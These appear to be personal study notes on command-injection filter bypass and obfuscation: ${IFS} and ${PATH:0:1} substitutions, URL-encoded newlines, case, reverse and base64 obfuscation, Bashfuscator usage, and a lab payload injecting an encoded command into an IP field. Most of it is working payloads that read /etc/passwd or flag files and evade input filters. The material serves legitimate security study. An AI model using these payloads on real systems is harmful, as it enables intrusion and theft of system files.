![[Pasted image 20260603191037.png]]

---
# `Bypass method`

### `/ Backslash` bypass

```shell
${IFS}
```

```shell
${PATH:0:1}
```
### `Hexadecimal` bypass

![[Pasted image 20260603195253.png]]
```
%09 = \t
%0a = \n
```

---
# `Obfuscating method`

### `Up case` obfuscation
> Alternate between lower and upper
```shell
$(tr "[A-Z]" "[a-z]"<<<"WhOaMi")
```
### Exemple
```shell
GET /index.php?to=tmp%26$({tr,"[A-Z]","[a-z]"}<<<"cAt${IFS}${PATH:0:1}flag.txt")
```
---
### `Reverse` obfuscation
> execute this command on your terminal
```shell
echo 'whoami' | rev
```
> execute this command in your payload
```
$(rev<<<'imaohw')
```
---
### `Base 64` obfuscation
> execute this command on your terminal
```shell
echo -n 'cat /etc/passwd | grep 33' | base64
```
> execute this command in your payload
```
bash<<<$(base64 -d<<<Y2F0IC9ldGMvcGFzc3dkIHwgZ3JlcCAzMw==)
```
> PS : You can use `xxd` for hex encoding

---
## `Tools`

| Tool                                                                         | Possibilities                                                  |
| ---------------------------------------------------------------------------- | -------------------------------------------------------------- |
| [Bashfuscator](https://github.com/Bashfuscator/Bashfuscator)                 | Bash obfuscation framework                                     |
| [Invoke-DOSfuscation](https://github.com/danielbohannon/Invoke-DOSfuscation) | Cmd.exe Command Obfuscation Generator & Detection Test Harness |

---
### `Bashfuscator exemple`

### install
```shell
https://github.com/Bashfuscator/Bashfuscator && cd Bashfuscator && pip3 install setuptools==65 && python3 setup.py install --user
```
### Input
> Execute this on your shell
```shell
./bashfuscator -c 'cat /etc/passwd' -s 1 -t 1 --no-mangling --layers 1
```
### Output
> Add this to your payload
```shell
bash -c 'eval "$(W0=(w \ t e c p s a / d);for Ll in 4 7 2 1 8 3 2 4 8 5 7 6 6 0 9;{ printf %s "${W0[$Ll]}";};)"'
```

---
## `labs Samples`

---

### IP Pinger on server
```shell
find /usr/share/ | grep root | grep mysql | tail -n 1
# This string will be encoded with next command
```
```shell
echo "find /usr/share/ | grep root | grep mysql | tail -n 1" | base64
```

```
ip=127.0.0.1%0abash<<<$(base64%09-d<<<ZmluZCAvdXNyL3NoYXJlLyB8IGdyZXAgcm9vdCB8IGdyZXAgbXlzcWwgfCB0YWlsIC1uIDE=)
```
> `%0a` = \n
> `%09` = \t
> `encoded in base64` 

---
